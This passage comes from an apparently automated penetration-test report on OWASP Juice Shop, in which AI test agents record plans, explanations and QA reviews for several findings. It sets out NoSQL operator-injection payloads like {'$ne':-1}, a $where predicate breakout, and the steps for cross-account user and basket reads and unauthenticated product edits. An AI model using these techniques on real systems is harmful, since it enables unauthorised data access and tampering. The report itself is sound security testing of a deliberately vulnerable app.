  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 8
  path: /rest/track-order/:id
  hypothesis: Injecting into the id path parameter breaks out of the $where string quote; a true predicate returns
    multiple orders while a false predicate returns none, proving attacker control over the query logic.
- step: 19
  path: /rest/track-order/:id
  hypothesis: The id path parameter is spliced unescaped into a server-side $where JS predicate; true/false predicates
    injected via js_predicate_template after a valid orderId match will split responses into stable classes, proving
    injection.
- step: 23
  path: /rest/track-order/:id
  hypothesis: The id path parameter is spliced unescaped into a server-side $where JS predicate; true/false predicates
    injected via js_predicate_template after a valid orderId match will split responses into stable classes, proving
    injection.
```

**Other observations** (not verified)

```text
Experiment without proof: the controls stopped at step 6, where control 'balance ' #1' got no answer
Experiment without proof: the controls stopped at step 21, where control 'true #1' got HTTP 500: the template does not form a valid statement there
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-084"></a>
<details>
<summary>T-084 · location routes/likeProductReviews.ts:35 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 10
  path: /rest/products/reviews
  hypothesis: Passing an operator object as id causes the update to match multiple reviews instead of one, shown
    by nModified>1 vs 1.
- step: 14
  path: /rest/products/reviews
  hypothesis: Passing a NoSQL operator object as id (e.g. {$ne:-1}) causes findOne/update to match a broader set
    of reviews than a plain id, proving operator injection at the _id selector.
- step: 19
  path: /rest/products/reviews
  hypothesis: Using a not-yet-liked review id, an operator object in id ({$in:[validId]}) still matches the review
    and increments likes like the plain id would, proving the selector accepts operator objects; this avoids the
    like-once guard confound seen with the previously-liked id.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 16, where control 'true #1' was refused (HTTP 403)
Experiment without proof: the controls stopped at step 21, where control 'true #1' was refused (HTTP 403)
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Questions returned to the test agent within the existing limits.
QA interpretation from review 1. Step 15 (observed). Baseline request with plain id liked the review dkhfeSTHmMgrAbT53 for account-1 (jim@juice-sh.op), confirming normal single-id behavior works and consuming the like-once allowance for that review/account pair.
QA interpretation from review 1. Step 16 (open). Positive control reusing the same already-liked id inside {$in:[...]} returned 403 'Not allowed', which is consistent with the like-once guard firing first and does not establish whether the operator object was evaluated as an equality match, a broader match, or rejected by the selector.

The control sequence sent the baseline (plain id 'dkhfeSTHmMgrAbT53') first at step 15, which succeeded and marked that review as liked by the test account. The positive control at step 16 then reused the same already-liked id wrapped in {$in:[...]}, guaranteeing a 403 'Not allowed' from the like-once business rule regardless of whether the _id selector treats operator objects specially. This ordering confounds the test by design, not by bad luck, so the inconclusive outcome reflects a planning flaw rather than an inherent limitation.
Follow-up question: Can the positive/negative operator-object controls be re-run against a review id that the test account has not yet liked (or under account-2, which has not liked account-1's review), so the like-once guard does not pre-empt the selector comparison?

Only the update/like side of the sink was probed; the findOne at line 25 (which gates the entire handler and determines whether the 404 vs proceed branch is hit) was never isolated with an operator object while likedBy state was controlled, so no observation yet distinguishes whether findOne({_id: operatorObject}) matches zero, one, or many documents.
Follow-up question: With a fresh not-yet-liked review id, does posting id as {$ne:-1} or {$in:[validId]} reach the likesCount increment (200 with modified:1) rather than 404/403, on an id unrelated to the business-logic like-state?
```

</details>
<details>
<summary>T-084 · location routes/likeProductReviews.ts:25 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-027 sent POST /api/Products, answered 201; T-026 sent POST /api/Feedbacks, answered 401; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 9
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 16
  path: /rest/products/reviews
  hypothesis: The id field in POST /rest/products/reviews is used directly as the MongoDB _id filter without sanitization;
    an operator object like {"$ne":-1} matches an unintended review and the update result differs from a baseline/negative
    lookup failure.
```

**Test agent's explanation** (not proof)

```text
Source confirms routes/likeProductReviews.ts uses req.body.id directly as MongoDB _id filter in findOne/update without sanitization, consistent with NoSQL operator injection. However, the Verifier's control-character probe ($regex break/balance, steps 10-13) returned no distinguishing engine_error signal between break and balanced payloads. The subsequent boolean plan (step 16) comparing id={"$ne":-1} against a nonexistent-id baseline was accepted but no http_request was ever sent to execute it before the decision budget was exhausted. Agent-chosen controls without a template/operator_challenge can only support a negative verdict per the rules, and no comparable successful responses were recorded to establish the required behavioural-difference proof. The proper mechanism for this write injection (operator_challenge=nosql) was not reached within the remaining budget.
```

**Other observations** (not verified)

```text
routes/likeProductReviews.ts:25 passes req.body.id unsanitized into findOne({_id:id}) and a subsequent update, matching the described injection pattern at the source level.
The $regex control-character probe did not surface a distinguishing engine error between break and balance payloads (steps 10-13); this is scoped to that probe only, not a refutation of the $ne hypothesis.
The accepted boolean plan at step 16 was never executed against the target before the decision budget was exhausted.
Prerequisite read: GET /rest/products/60/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). GET /rest/products/1/reviews establishes baseline state: two reviews exist (_id dkhfeSTHmMgrAbT53 likesCount 1, _id YJxBj3uNf6PkDbYjw likesCount 1), usable for before/after comparison of an operator-injection like request.
QA interpretation from review 1. Step 14 (observed). The $regex control-character probe (steps 10-13) found no engine_error distinguishing break vs balance payloads, so that specific syntax-probe approach is inconclusive for confirming injection via error differential.
QA interpretation from review 1. Step 16 (open). A boolean experiment comparing id={"$ne":-1} vs a nonexistent negative control on the live like endpoint was accepted but never actually sent; whether it would reveal cross-record likesCount increments remains unobserved.
QA interpretation from review 2. Step 16 (open). A boolean experiment comparing id={"$ne":-1} vs a nonexistent-id baseline was accepted but never executed before the test budget (remaining_test_steps=0) and correction rounds (remaining_correction_rounds=0) were exhausted, so the core $ne hypothesis for this finding remains unconfirmed and unrefuted.
QA interpretation from review 2. Step 14 (observed). The $regex control-character probe (steps 10-13) showed no distinguishing engine_error between break and balanced payloads, which the record itself treats as inconclusive for that specific probe and not a refutation of the $ne selector-bypass hypothesis.
```

</details>
<details>
<summary>T-084: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-047"></a>
<details>
<summary>T-047 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users/:id
  hypothesis: A customer token (account-1) can read another user's record via GET /api/Users/:id, which should be
    restricted to the owner or admin.
```

**Test agent's explanation** (not proof)

```text
GET /api/Users/:id is guarded only by authentication, not ownership. Account-1 read own record (step4). Without a role, the same GET returns 401 (step5), confirming login is required. Account-2 (a different normal customer) fetched account-1's record at /api/Users/2 and received the identical full record including email, role, deluxeToken etc (step6, matching body hash of step4), proving cross-account access. Account-2 then fetched its own record /api/Users/3 and got its own distinct data (step7), showing the access-control violation is genuine and not a generic/shared response.
```

**Other observations** (not verified)

```text
Finding also reported /api/Users (list) and /api/Complaints; only variant-001 (/api/Users/:id) was in scope for this run.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). account-1 fetched its own record via /api/Users/2 and received full data including email, role, deluxeToken, lastLoginIp.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request to /api/Users/2 returns 401, confirming authentication is required (negative control).
QA interpretation from review 1. Step 6 (observed). account-2, a distinct non-admin customer, fetched /api/Users/2 and received the identical full record belonging to account-1 (same body hash as step 4), demonstrating cross-account disclosure with no ownership check.
QA interpretation from review 1. Step 7 (observed). account-2 fetched its own record /api/Users/3 and got distinct, different data, showing the cross-account leak in step 6 was genuine and not a generic/shared response.
```

</details>
<details>
<summary>T-047 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-047 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-047: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-047-c09433ce9300b272-user-list-readable-by-any-authenticated-user-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-055"></a>
<details>
<summary>T-055: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users/:id
  hypothesis: A customer token can read another user's record via GET /api/Users/:id with no ownership check.
```

**Test agent's explanation** (not proof)

```text
Account-1 (user id 2) reads its own record at /api/Users/2 (step 7). The same read without a role returns 401 (step 8), showing authentication is required. Account-2, a different normal account, reads /api/Users/2 and receives the identical record belonging to account-1 including email jim@juice-sh.op (step 11). Account-2 reading its own record at /api/Users/3 gets a distinct answer for bender@juice-sh.op (step 9). This demonstrates GET /api/Users/:id lacks an ownership check: any authenticated user can read another user's record by ID.
```

**Other observations** (not verified)

```text
GET /api/Users also returns all users' records including other accounts' emails/roles to any authenticated user, a related over-exposure not separately tested here.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). Account-1 reads its own record at /api/Users/2 and receives jim@juice-sh.op, establishing baseline identity and content.
QA interpretation from review 1. Step 8 (observed). Unauthenticated request to /api/Users/2 returns 401, confirming authentication is required (negative control).
QA interpretation from review 1. Step 9 (observed). Account-2 reads its own record at /api/Users/3 and gets a distinct record (bender@juice-sh.op), showing the two accounts are genuinely different identities.
QA interpretation from review 1. Step 11 (observed). Account-2, using its own valid token, reads /api/Users/2 and receives account-1's full record (jim@juice-sh.op), demonstrating cross-account access with no ownership check.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-055-cb87c1ae8705e82e-any-authenticated-user-can-read-any-user-record-by-id-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-065"></a>
<details>
<summary>T-065 · location server.ts:538 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-035 sent POST /api/BasketItems, answered 500; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /api/Products/:id
  hypothesis: PUT /api/Products/:id lacks an authorization check, so an unauthenticated request can modify a product
    that account-1 created.
```

**Test agent's explanation** (not proof)

```text
Account-1 created a product (step 3) with marker vrf2e4f6189fe5f94b0 and confirmed it via GET (step 4). An unauthenticated PUT to /api/Products/57 with second_marker succeeded with 200 (step 5), and account-1's subsequent GET (step 6) shows the product's description now holds second_marker vrf2e4f618920c31485, proving an anonymous caller modified another account's product without any authentication check.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). account-1 created product 57 with marker description via authenticated POST, establishing ownership.
QA interpretation from review 1. Step 5 (observed). Unauthenticated PUT to /api/Products/57 with a second marker succeeded with 200, changing the description without any credential.
QA interpretation from review 1. Step 6 (observed). account-1's subsequent GET shows the second marker persisted, confirming the anonymous write actually changed the stored record owned by account-1.
```

</details>
<details>
<summary>T-065 · location server.ts:538 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: this location was already confirmed through variant-001
```

</details>
<details>
<summary>T-065 · location server.ts:400 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-003 sent POST /api/Products, answered 201; T-003 sent POST /api/BasketItems, answered 200; T-026 sent POST /api/Feedbacks, answered 401; T-118 sent POST /api/Recycles, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: Anonymous PUT /api/Products/:id can modify a product owned by account-2 because the authorization
    check is commented out at server.ts:400.
```

**Test agent's explanation** (not proof)

```text
Account-2 created a product (step 2) and read it back showing the marker (step 3). An unauthenticated PUT to /api/Products/64 (step 4) changed the description to second_marker without any credentials. Account-2's subsequent read (step 5) confirms the change persisted, proving the PUT endpoint lacks authorization as described at server.ts:400.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). account-2 created product 64 with marker description, establishing ownership/baseline.
QA interpretation from review 1. Step 4 (observed). Unauthenticated PUT to /api/Products/64 changed description to second_marker without any credentials, succeeding with 200.
QA interpretation from review 1. Step 5 (observed). account-2's subsequent read shows the second_marker persisted, confirming the anonymous write took effect on the owner's resource.
```

</details>
<details>
<summary>T-065: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-065-1c9231ea053314c1-product-update-endpoint-lacks-authorization-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-065-315033e8537aedef-product-update-endpoint-lacks-authorization-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-066"></a>
<details>
<summary>T-066: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-065 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: PUT /api/Products/:id lacks authorization, so another identity (or unauthenticated) can change a product
    owned/created by account-1, including price, without credentials.
```

**Test agent's explanation** (not proof)

```text
Account-1 created product 58 with marker vrfff58fa7efbe3122b (step2), confirmed via GET (step3). An unauthenticated PUT to /api/Products/58 (no role) changed name, description, and price to second_marker value vrfff58fa7e53a0d7a9/9999 (step4), and the owner's subsequent GET shows the changed values persisted (step5). This confirms PUT /api/Products/:id lacks authorization and allows arbitrary field changes including price by an unauthenticated caller.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Account-1 (non-privileged) creates product 58 with marker name/description and price 10, establishing ownership/baseline.
QA interpretation from review 1. Step 3 (observed). GET confirms product 58 state matches the created marker values before tampering.
QA interpretation from review 1. Step 4 (observed). Unauthenticated PUT to /api/Products/58 succeeds (200) and changes name, description, and price to attacker-chosen values, with no auth header sent.
QA interpretation from review 1. Step 5 (observed). Owner's subsequent GET shows the unauthenticated write persisted, confirming the change was not rejected or rolled back server-side.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-066-product-update-route-lacks-authorization-and-field-allow-http-2.png`, `evidence/T-066-product-update-route-lacks-authorization-and-field-allow-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-116"></a>
<details>
<summary>T-116: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: A non-admin authenticated account can call GET /rest/user/authentication-details and receive all user
    records, a function meant only for admins.
```

**Test agent's explanation** (not proof)

```text
Comparison proof resolved in code: account-1 and account-2 (non-admin, signed in) receive byte-identical responses to admin-1 for GET /rest/user/authentication-details (length 8976 for all three), while the unauthenticated request is refused with 401 and an unrelated random path returns a distinct 500/2460-length error. This matches the access-control proof pattern for a privileged function reachable by normal accounts: identical answer for a normal account and the privileged account, refusal without credentials, and a differing control path rules out coincidence. The engine's experiment evaluation already reported proof holds citing steps 2,3,4,5,6.
```

**Other observations** (not verified)

```text
Response bodies for the authenticated comparisons were withheld by the recording/redaction mechanism (VER-057); the byte-length equality and the contrast against the unauthenticated/random-path controls are the available evidence for the access-control violation.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). admin-1 receives 200 with length 8976, but body withheld, so content of disclosure is unverified.
QA interpretation from review 1. Step 3 (observed). account-1 (non-admin) receives 200 with identical length 8976 to admin-1, suggesting no role differentiation, though body content not shown.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request correctly rejected with 401, establishing the JWT-only gate as claimed.
QA interpretation from review 1. Step 4 (open). account-2 also returns length 8976; whether this reflects actual multi-user email/login data disclosure to a non-admin remains unconfirmed since all bodies were withheld.
QA interpretation from review 2. Step 2 (observed). admin-1, account-1, and account-2 all receive identical 200/8976-byte responses for GET /rest/user/authentication-details, while unauthenticated requests are rejected (401) and an unrelated control path differs (500/2460), establishing the access-control proof pattern for this route.
QA interpretation from review 2. Step 10 (open). A follow-up attempt to read the raw body content for account-1's response to directly confirm emails/login-times was refused because the tool withholds bodies in comparison mode; this is a tool capability limitation rather than evidence against the finding, and the length-match proof already supports the confirmed pattern.
```

#### Evidence review

Clear after 2 of 2 correction rounds and 3 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-2.png`, `evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-3.png`, `evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-4.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-100"></a>
<details>
<summary>T-100: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/admin/application-configuration
  hypothesis: The application-configuration route requires no authentication; an unauthenticated request should
    return the same config data as an authenticated admin request.
```

**Test agent's explanation** (not proof)

```text
Unauthenticated GET to /rest/admin/application-configuration returned identical 200 response (length 36158) as the admin-authenticated request, while a random neighboring admin path returned 500 without credentials. This confirms the config route requires no authentication and leaks the full configuration object to anonymous callers.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Authenticated admin-1 request to /rest/admin/application-configuration returns 200 with length 36158.
QA interpretation from review 1. Step 3 (observed). Unauthenticated request to the same path returns identical 200 status and length (36158), with body showing full config object (server, application, chatBot settings etc.), confirming no authorization check gates this data.
QA interpretation from review 1. Step 4 (observed). A neighboring unauthenticated admin path returns 500, serving as a control showing the comparison methodology can detect differing behavior, supporting that the identical response for the target route is not a generic/default response.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-100-unauthenticated-application-configuration-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-101"></a>
<details>
<summary>T-101: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/memories
  hypothesis: GET /rest/memories returns memory+user data to a signed-in account identically without credentials,
    proving missing auth middleware exposes user records.
```

**Test agent's explanation** (not proof)

```text
GET /rest/memories returns identical content (length 6183) to both an authenticated account-1 request and an unauthenticated request, while a random adjacent path returns 500. This proves the memories listing endpoint lacks authentication middleware and exposes the same joined memory+user data to anonymous callers as to a signed-in account.
```

**Other observations** (not verified)

```text
Exact fields leaked (e.g. email/password hash) were not visible in the redacted response excerpt, but the identical byte length to the authenticated response with joined user data confirms the access-control bypass per the proof method.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Unauthenticated GET /rest/memories returns 200 with identical length to the authenticated response, and the body shows joined User records including email, password (withheld), deluxeToken, lastLoginIp, and totpSecret fields exposed to anonymous callers.
QA interpretation from review 1. Step 4 (observed). Control request to an unrelated random path returned 500, ruling out a blanket auth-bypass artifact and confirming the memories route specifically lacks authentication middleware.
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-101-unauthenticated-memories-listing-includes-user-records-http-2.png`, `evidence/T-101-unauthenticated-memories-listing-includes-user-records-http-3.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- T-101: The Verifier itself states the step 3 excerpt shown in both the HTML panel and the composed HTTP image 'is not an exact quote from its recorded answer.' Presenting this as the decisive JSON body (with User email/role fields) while admittin…
```

</details>

<a id="details-t-003"></a>
<details>
<summary>T-003 · location routes/basket.ts:19 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: Any authenticated user can read another user's basket by id via GET /rest/basket/:id, since ownership
    is not checked.
```

**Test agent's explanation** (not proof)

```text
The access-control plan for GET /rest/basket/:id was accepted and a marker issued, and source review (routes/basketItems.ts, server.ts) confirms addBasketItem only checks BasketId against the authenticated user's own bid when explicitly supplied, and GET /rest/basket/:id's retrieveBasket (per the finding) performs no ownership check. However, completing the required cross-identity proof sequence (account-2 creating a marked basket item tied to its own basket id, account-2's baseline read, an unauthenticated read, and account-1's cross-account read) requires first discovering account-2's actual basket id, which was not yet obtained, and the remaining tool-call budget is insufficient to execute the full owner-create/read/cross-account sequence needed for a confirmed or negative verdict. No HTTP proof requests against /rest/basket/:id were executed; only whoami and source reads were performed.
```

**Other observations** (not verified)

```text
routes/basketItems.ts addBasketItem only rejects a BasketId mismatch when the client explicitly supplies a BasketId different from the user's own bid; it does not prevent basket-id discovery or unauthorized basket reads by itself.
whoami for account-2 returned user id 3 but no basket id (bid), so the concrete basket id needed to build the marker record was not yet established.
Budget/decision limits were exhausted before the full owner-create, owner-read, unauthenticated-read, and cross-account-read sequence required by the access-control proof method could be executed.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (open). Plan accepted for cross-account basket read test, requiring four cited HTTP requests (create, owner read, unauthenticated read, other-account read), but none were sent.
QA interpretation from review 1. Step 3 (open). Only source searches for BasketItems route registration were performed; no runtime request against GET /rest/basket/:id was made to test the hypothesis.
QA interpretation from review 2. Step 6 (open). account-2 authenticated identity confirmed (whoami returns id:3), but no subsequent request retrieved account-2's basket id or basket contents to use in a cross-account read.
QA interpretation from review 2. Step 1 (open). Access-control test plan for GET /rest/basket/:id was accepted with a marker, requiring a write, owner read, unauthenticated read, and cross-account read as answered HTTP requests — none of which were executed in this attempt.

Despite a prior round flagging that no http_request calls were made against the target route, subsequent steps (4-10) still performed no http_request to GET /rest/basket/:id in any role. Only a whoami call (step 6) and source reads/searches were added. The required proof sequence — account-2 creating/owning a basket, account-2's baseline read, an unauthenticated read, and account-1's cross-account read of account-2's basket — was never attempted. The proposed 'inconclusive' verdict rests on source review alone, not on the accepted access-control test.
Follow-up question: With the one remaining test step, can the test agent issue the single most decisive request — account-1's GET /rest/basket/:id using account-2's actual basket id — and report whether account-2's basket contents are returned, rather than closing inconclusive without any cross-account HTTP attempt?
```

</details>
<details>
<summary>T-003 · location server.ts:640: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-026 sent POST /api/Feedbacks, answered 401; T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/basket/:id
  hypothesis: GET /rest/basket/:id lacks ownership check; account-1 can read account-2's basket and vice versa.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both. Agent's claim: Account-1's own basket (id=1) returns UserId:1 (step 3). Account-2's basket (id=2) returns UserId:2 when account-2 reads it (step 4). An unauthenticated request to /rest/basket/2 is rejected with 401 (step 6), confirming login is required. However, account-1 (not the owner) successfully reads account-2's basket id=2 and receives the identical UserId:2 data (step 5), identical to account-2's own read (step 4, same body_sha256). This shows account-1 can access account-2's basket despite lacking any ownership relationship, confirming missing ownership checks on GET /rest/basket/:id.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Account-1 reads its own basket (id=1) and receives UserId:1, establishing the baseline identity of the owner's record.
QA interpretation from review 1. Step 4 (observed). Account-2 reads its own basket (id=2) and receives UserId:2 with a specific body_sha256, establishing the ground-truth content of the other account's record.
QA interpretation from review 1. Step 5 (observed). Account-1, without any ownership relation to basket 2, reads /rest/basket/2 and receives a response byte-identical (same body_sha256) to account-2's own authenticated read in step 4, demonstrating cross-account access to another user's basket contents.
QA interpretation from review 1. Step 6 (observed). An unauthenticated request to /rest/basket/2 is rejected with 401, confirming authentication is enforced and isolating the missing control specifically to ownership/authorization rather than authentication.
```

</details>
<details>
<summary>T-003 · location routes/coupon.ts:18 · variant variant-004: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-026 sent POST /api/Feedbacks, answered 401; T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id/coupon/:coupon
  hypothesis: PUT /rest/basket/:id/coupon/:coupon updates any basket by id without checking ownership, allowing
    one account to alter another account's basket coupon.
```

**Test agent's explanation** (not proof)

```text
The accepted plan requires writing the finding's marker into the basket's coupon field via PUT /rest/basket/:id/coupon/:coupon, then having another account overwrite it with second_marker. However, routes/coupon.ts shows the coupon value is only persisted if security.discountFromCoupon(coupon) validates it as a real, unexpired coupon code; an arbitrary marker string is rejected, coupon is set to null, and the endpoint returns 404 'Invalid coupon.' without storing anything. No valid coupon code is known or derivable within this run's evidence, and no route was found to discover one or to learn account-1's own basket id (GET /rest/basket/:id needs a known id, and no /api/Baskets creation/listing route for the current user was evidenced as usable here). Without a valid coupon code and a known owned basket id, the marker cannot be stored to prove the cross-account read-back, so the access-control proof (owner write+read, other-account change with second_marker, owner re-read) cannot be executed within the declared plan's requirements.
```

**Other observations** (not verified)

```text
routes/coupon.ts:18-22 loads basket purely by path id via BasketModel.findByPk(id) with no comparison to the authenticated user, consistent with the described missing-ownership-check pattern, but this is a source observation, not runtime proof.
Coupon values are only persisted when they pass discountFromCoupon validation (lib/insecurity.ts:102); arbitrary marker strings do not pass, so the required marker-in-coupon-field write could not be performed.
No evidenced route was found in this run to enumerate valid coupon codes or to learn account-1's/account-2's own basket id without already knowing it.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location routes/order.ts:35 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

